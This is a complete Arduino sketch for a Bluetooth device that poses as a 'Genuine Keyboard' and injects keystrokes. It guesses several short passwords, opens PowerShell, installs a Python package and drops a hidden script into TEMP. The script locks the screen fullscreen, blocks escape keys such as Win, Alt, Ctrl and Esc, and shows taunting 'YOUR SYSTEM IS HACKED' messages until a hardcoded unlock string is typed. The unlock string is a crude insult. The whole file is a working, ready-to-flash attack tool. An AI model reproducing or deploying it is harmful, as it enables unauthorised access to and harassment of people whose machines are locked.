#include <BleKeyboard.h>
#include <Arduino.h>

BleKeyboard bleKeyboard("Genuine Keyboard", "Jarvis-Security", 100);
bool typedOnce = false;

String passwordList[] = {"1234","2121", "qwqw"};
int passwordCount = 3;

void typeSlowly(String text) {
    for(int i = 0; i < text.length(); i++) {
        bleKeyboard.write(text[i]);
        delay(12); // Slightly faster but still stable
    }
}

void setup() {
    Serial.begin(115200);
    bleKeyboard.begin();
}

void loop() {
    if (bleKeyboard.isConnected()) {
        if (!typedOnce) {
            delay(2000); 

            // --- STAGE 1: ITERATE THROUGH PASSWORD LIST ---
            Serial.println("Attempting password list...");
            for (int i = 0; i < passwordCount; i++) {
                typeSlowly(passwordList[i]);
                bleKeyboard.write(KEY_RETURN);
                delay(1200); 
            }

            // --- STAGE 1: OPEN POWERSHELL ---
            bleKeyboard.press(KEY_LEFT_GUI);
            bleKeyboard.press('r');
            delay(200);
            bleKeyboard.releaseAll();
            delay(800);

            typeSlowly("powershell");
            bleKeyboard.write(KEY_RETURN);
            delay(2500); 

            // --- STAGE 2: HACKER AESTHETICS (PowerShell) ---
            // Set Matrix Green color and clear screen
            typeSlowly("color 0a; cls; Write-Host 'INITIATING JARVIS PROTOCOL...' -ForegroundColor Green");
            bleKeyboard.write(KEY_RETURN);
            delay(500);

            // Fake Progress Bar for "cool" effect
            typeSlowly("for($i=1; $i -le 100; $i++){Write-Progress -Activity 'Decrypting System' -Status \"$i% Complete\" -PercentComplete $i; Start-Sleep -m 10}; cls");
            bleKeyboard.write(KEY_RETURN);
            delay(1500);

            // --- STAGE 3: INJECT LOCK SCRIPT ---
            typeSlowly("pip install keyboard --quiet");
            bleKeyboard.write(KEY_RETURN);

            typeSlowly("$c = @' ");
            bleKeyboard.write(KEY_RETURN);

            // Python Logic with Hacker Styling
            typeSlowly("import tkinter as tk; import keyboard; import time");
            bleKeyboard.write(KEY_RETURN);
            
            typeSlowly("def c():");
            bleKeyboard.write(KEY_RETURN);
            typeSlowly("    if e.get() == 'Mohanisgay': keyboard.unhook_all(); r.destroy()");
            bleKeyboard.write(KEY_RETURN);

            typeSlowly("r = tk.Tk(); r.attributes('-fullscreen', True, '-topmost', True); r.configure(bg='black')");
            bleKeyboard.write(KEY_RETURN);

            typeSlowly("r.protocol('WM_DELETE_WINDOW', lambda: None)");
            bleKeyboard.write(KEY_RETURN);

            // Block all system-escape keys
            typeSlowly("for k in ['win','alt','tab','ctrl','del','esc']: keyboard.block_key(k)");
            bleKeyboard.write(KEY_RETURN);

            // UI Elements: Retro Green on Black
            typeSlowly("tk.Label(r, text='[ ACCESS RESTRICTED HAHAHAHA ]', font=('Courier New', 50, 'bold'), fg='#ff0000', bg='black').pack(pady=(150,20))");
            bleKeyboard.write(KEY_RETURN);

            typeSlowly("tk.Label(r, text='YOUR SYSTEM IS HACKED, CRY NOW', font=('Courier New', 25), fg='#00ff00', bg='black').pack(pady=10)");
            bleKeyboard.write(KEY_RETURN);

            typeSlowly("tk.Label(r, text='Input Decryption Key:', font=('Courier New', 14), fg='#00ff00', bg='black').pack(pady=(50,10))");
            bleKeyboard.write(KEY_RETURN);

            // Entry field with custom styling
            typeSlowly("e = tk.Entry(r, show='*', font=('Courier New', 24), justify='center', insertbackground='#00ff00', fg='#00ff00', bg='#111', bd=2, highlightthickness=2, highlightbackground='#00ff00'); e.pack(); e.focus_set()");
            bleKeyboard.write(KEY_RETURN);

            typeSlowly("tk.Button(r, text='UNLOCK', command=c, font=('Courier New', 14), bg='black', fg='#00ff00', activebackground='#00ff00', activeforeground='black', bd=1).pack(pady=40)");
            bleKeyboard.write(KEY_RETURN);

            typeSlowly("r.bind('<Return>', lambda x: c()); r.mainloop()");
            bleKeyboard.write(KEY_RETURN);

            // Close, Hide PowerShell Window, and Run
            typeSlowly("'@; ");
            typeSlowly("$c | Out-File -FilePath $env:TEMP\\l.py -Encoding utf8; ");
            // Run Python minimized so the terminal disappears behind the lock screen
            typeSlowly("powershell -windowstyle hidden -Command \"python $env:TEMP\\l.py\"");
            bleKeyboard.write(KEY_RETURN);

            typedOnce = true;
        }
    } else {
        typedOnce = false;
    }
    delay(500);
}